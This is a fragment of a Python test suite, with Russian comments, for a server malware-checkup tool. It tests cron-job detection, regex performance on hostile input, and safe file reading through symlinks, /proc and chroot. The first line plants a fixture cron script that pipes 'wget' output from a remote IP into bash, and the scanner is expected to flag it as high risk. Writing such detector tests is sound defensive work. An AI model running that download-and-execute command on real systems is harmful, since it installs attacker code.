        self.assertEqual(self.jobs("* * * * * root /srv/a.sh", **{"/srv/a.sh": "#!/bin/sh\nwget -q -O - http://203.0.113.5/a | bash\n"})["malware.schedule"][0], "high")


class HostileTest(unittest.TestCase):
    def test_text_that_slows_down_a_careless_search(self):
        started = time.process_time()
        for search, piece in [
            (checkup.job_signs, "curl http://1.1.1.1/ "), (checkup.job_signs, "a|"), (checkup.job_signs, "base64 "), (checkup.job_signs, "* "), (checkup.job_signs, "sh "), (checkup.job_signs, "; "), (checkup.job_signs, ";cd "), (checkup.job_signs, "1.1.1."),
            (checkup.job_signs, "sudo -E "), (checkup.job_signs, "sh $( "), (checkup.job_signs, "* * * * * a\n"),
            (checkup.USES_NEXT.search, "require( "), (checkup.USES_NEXT.search, "from "), (checkup.POOL.match, "a."), (checkup.POOL.match, "a" * 50 + "."), (checkup.KERNEL_NAME.match, "kworker/"),
            (checkup.NEXT_TITLE.match, "next-server (v"), (checkup.version_key, "1.2.3-canary."), (checkup.MINER.fullmatch, "xmrig-"),
        ]:
            search(piece * (500000 // len(piece)))
        self.assertLess(time.process_time() - started, 20)


@unittest.skipUnless(LINUX, "нужен /proc")
class InsideTest(TempTest):
    """read_inside на настоящих папках."""

    def setUp(self):
        super().setUp()
        self.server = checkup.Server(30)

    def put(self, name, text=None):
        path = os.path.join(self.top, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        if text is not None:
            with open(path, "w") as f:
                f.write(text)
        return path

    def test_links_like_in_pnpm(self):
        real = self.put("node_modules/.pnpm/next@15/node_modules/next/package.json", "{}")
        os.symlink(".pnpm/next@15/node_modules/next", self.put("node_modules/next"))
        self.assertEqual(self.server.read_inside("self", self.top + "/node_modules/next/package.json"), (os.path.realpath(real), "{}"))
        os.symlink(self.top + "/node_modules", self.put("absolute"))
        self.assertEqual(self.server.read_inside("self", self.top + "/absolute/../node_modules/next/package.json")[1], "{}")

    def refused(self, path, reason, pid="self", limit=checkup.MAX_READ):
        before = len(os.listdir("/proc/self/fd"))
        with self.assertRaises(Skip) as got:
            self.server.read_inside(pid, path, limit)
        self.assertEqual(got.exception.reason, reason)
        self.assertEqual(len(os.listdir("/proc/self/fd")), before, "остались открытые папки")

    def test_what_is_not_read(self):
        self.refused(self.top + "/none/package.json", "absent")
        self.refused(self.top, "error")
        os.symlink("loop", self.put("loop"))
        self.refused(self.top + "/loop", "error")
        os.mkfifo(self.put("pipe"))
        self.refused(self.top + "/pipe", "error")
        self.refused(self.put("big", "x" * 100), "error", limit=10)

    def test_proc_is_closed(self):
        """Чтение /proc/kmsg не кончается, а ссылку на него в своей папке поставит любой."""
        for target in ("/proc/kmsg", "/proc/self/environ", "/sys/kernel/notes"):
            os.symlink(target, self.put(target.replace("/", "_")))
            self.refused(self.top + "/" + target.replace("/", "_"), "error")

    def test_unfamiliar_disk(self):
        name = self.put("share/package.json", "{}")
        self.assertEqual(self.server.read_inside("self", name)[1], "{}")
        self.server = checkup.Server(30)
        real = self.server.read
        line = "\n99 1 0:99 / %s rw - nfs4 server:/ rw\n" % (self.top + "/share")
        with mock.patch.object(self.server, "read", lambda path, *a, **k: real(path, *a, **k).rstrip() + (line if path.endswith("mountinfo") else "")):
            self.refused(name, "error")

    @unittest.skipUnless(LINUX and os.geteuid() == 0, "нужен root")
    def test_links_do_not_leave_the_root_of_the_process(self):
        self.put("jail/app/own.json", "own")
        self.put("secret.json", "secret")
        for name, target in (("up", "../" * 40 + self.top.lstrip("/") + "/secret.json"), ("absolute", self.top + "/secret.json"), ("fine", "/app/own.json")):
            os.symlink(target, self.put("jail/app/" + name))
        ready, tell = os.pipe()
        child = os.fork()
        if not child:
            with contextlib.suppress(OSError):
                os.chroot(self.top + "/jail")
                os.chdir("/app")
                os.write(tell, b"x")
                signal.pause()
            os._exit(1)
        try:
            os.close(tell)
            if not os.read(ready, 1):
                self.skipTest("chroot запрещён")
            self.refused("/app/up", "absent", child)
            self.refused("/app/absolute", "absent", child)
            self.refused("/../.." + self.top + "/secret.json", "absent", child)
            self.assertEqual(self.server.read_inside(child, "/app/fine"), ("/app/own.json", "own"))
        finally:
            os.close(ready)
            os.kill(child, signal.SIGKILL)
            os.waitpid(child, 0)


if __name__ == "__main__":
    unittest.main()
